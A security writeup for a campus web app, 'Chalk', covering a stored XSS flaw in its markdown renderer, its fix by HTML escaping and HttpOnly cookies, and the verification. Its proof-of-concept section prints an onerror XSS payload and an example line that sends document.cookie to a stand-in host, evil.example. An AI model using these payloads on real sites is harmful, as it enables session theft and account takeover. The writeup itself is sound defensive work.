# Chalk — Security Defect Writeup

## Summary

Chalk had a **stored (persistent) cross-site scripting (XSS)** vulnerability on
the public wall. Any logged-in member could publish a post whose body contained
raw HTML/JavaScript, and that script would execute in the browser of **every
visitor who loaded the wall** — including officers. Because the session cookie
was also readable from JavaScript, the same bug could be used to steal other
users' sessions (including an officer's) and reach the officer-only desk.

- **Type:** Stored XSS (CWE-79), amplified by a non-`HttpOnly` session cookie
  (CWE-1004).
- **Where:** `lib/markdown.js` (`renderMarkdown`) → rendered via
  `components/PostBody.js` with `dangerouslySetInnerHTML`.
- **Who can trigger it:** any registered `.edu` member (registration is open).
- **Impact:** script execution in other users' sessions, session/cookie theft,
  privilege escalation to the officer desk, defacement of the wall.

## Root cause

Post bodies are untrusted user input. `renderMarkdown` applied a series of
regex replacements to turn lightweight markdown into HTML, but it **never
escaped the input first**, and the result was injected into the page with
`dangerouslySetInnerHTML`:

```js
// lib/markdown.js (before)
function escapeUnused(_src) {
  return _src;            // <-- named "escape" but does nothing
}

function renderMarkdown(src) {
  const text = String(src ?? "");
  return escapeUnused(text)
    .replace(/^### (.+)$/gm, "<h3>$1</h3>")
    // ...bold / italic / code / links / lists...
    .replace(/\n/g, "<br>");
}
```

```js
// components/PostBody.js
<div className="post-body" dangerouslySetInnerHTML={{ __html: html }} />
```

So any HTML a user typed — `<img>`, `<script>`, event handlers like
`onerror=` — passed straight through to the DOM and executed. The link rule
also built `<a href="$2">` from raw input, so `[x](javascript:…)` produced a
script-executing link.

## How to trigger it (proof of concept)

1. Register or sign in as any member (e.g. the seeded `maya@campus.edu` /
   `campus123`).
2. Go to **Post** (`/compose`) and submit this as the body:

   ```
   <img src=x onerror="alert(document.cookie)">
   ```

3. Return to the wall (`/`). The image fails to load, its `onerror` fires, and
   an alert pops up showing the viewer's cookies — **for anyone** who opens the
   wall, not just the author.

A real attacker would swap the `alert` for exfiltration, e.g.
`onerror="fetch('https://evil.example/c?'+document.cookie)"`, silently stealing
the session token of every member and officer who views the board. With the
token, they could impersonate an officer and read the officer desk (`/mod`),
which holds things like the cage combination.

**Observed during testing:** the payload executed and
`document.cookie` returned the raw `chalk_session=…` token, confirming both the
script execution and that the cookie was not `HttpOnly`.

## The fix

### 1. Escape first, then render a fixed, known-safe vocabulary (`lib/markdown.js`)

The body is now HTML-escaped **before** any markdown processing, so raw HTML a
user types becomes inert visible text. Only after escaping do we introduce our
own small set of tags (`<strong>`, `<em>`, `<code>`, `<h1-3>`, `<a>`, `<ul>`,
`<li>`, `<br>`). Link targets are additionally restricted to safe schemes
(`http(s):`, `mailto:`, and site-relative `/…`); anything else — `javascript:`,
`data:`, etc. — is rewritten to a harmless `#`.

```js
function escapeHtml(src) {
  return String(src ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function safeUrl(url) {
  const raw = String(url).trim();
  if (/^https?:\/\//i.test(raw)) return raw;
  if (/^mailto:/i.test(raw)) return raw;
  if (/^\//.test(raw)) return raw;   // site-relative, e.g. /mod
  return "#";
}

function renderMarkdown(src) {
  const text = escapeHtml(src);      // <-- the key change
  return text
    .replace(/^### (.+)$/gm, "<h3>$1</h3>")
    // ...headings / bold / italic / code...
    .replace(/\[([^\]]+)\]\(([^)]+)\)/g,
      (_m, label, url) => `<a href="${safeUrl(url)}">${label}</a>`)
    .replace(/^[-*] (.+)$/gm, "<li>$1</li>")
    .replace(/(<li>.*<\/li>)/s, "<ul>$1</ul>")
    .replace(/\n/g, "<br>");
}
```

### 2. Defense in depth: make the session cookie `HttpOnly` (`lib/actions.js`)

The `chalk_session` cookie is only ever read on the server (via
`cookies()`), so there is no reason for client JavaScript to see it. Adding
`httpOnly: true` means that even if an XSS slipped through in the future, the
script could not read or steal the session token.

```js
jar.set("chalk_session", token, {
  path: "/",
  httpOnly: true,     // <-- added (both loginAction and registerAction)
  sameSite: "lax",
  maxAge: 60 * 60 * 24 * 14
});
```

## Why this doesn't break normal markdown

The escape step only converts the five HTML-significant characters
(`& < > " '`) to entities; it does not touch markdown syntax characters like
`*`, `` ` ``, `#`, `[`, `]`, `(`, `)`. The markdown rules then run on the
escaped text exactly as before, so the tags they emit are the only HTML in the
output.

Verified rendering (unchanged from before the patch):

| Input | Output |
|---|---|
| `**bold**` | `<strong>bold</strong>` |
| `*italic*` | `<em>italic</em>` |
| `` `code` `` | `<code>code</code>` |
| `## Shop hours` | `<h2>Shop hours</h2>` |
| `[team handbook](/mod)` | `<a href="/mod">team handbook</a>` |
| `[site](https://udel.edu)` | `<a href="https://udel.edu">site</a>` |
| `- one` / `- two` | `<ul><li>one</li>…<li>two</li></ul>` |
| `https://a.com?b=1&c=2` in a link | `href="https://a.com?b=1&amp;c=2"` (correct) |

Verified neutralized:

| Input | Output (inert) |
|---|---|
| `<img src=x onerror="alert(document.cookie)">` | `&lt;img src=x onerror=&quot;…&quot;&gt;` (shown as text) |
| `<script>…</script>` | `&lt;script&gt;…&lt;/script&gt;` (shown as text) |
| `[click](javascript:alert(1))` | `<a href="#">click</a>` |
| `[x](data:text/html,…)` | `<a href="#">x</a>` |

## How the fix was verified

1. **Unit-level:** ran `renderMarkdown` against the table above — all markdown
   renders correctly, all payloads are neutralized.
2. **Live app:** with the seeded malicious post on the wall, reloaded `/`. The
   post now displays as literal text `<img src=x onerror="alert(document.cookie)">`
   and no script runs (no alert, inspecting the rendered node shows the escaped
   entities, not an `<img>` element).
3. **Cookie hardening:** signed out and back in; `document.cookie` no longer
   contains `chalk_session`, confirming the cookie is now `HttpOnly`.
4. **Build:** `npm run build` completes successfully.
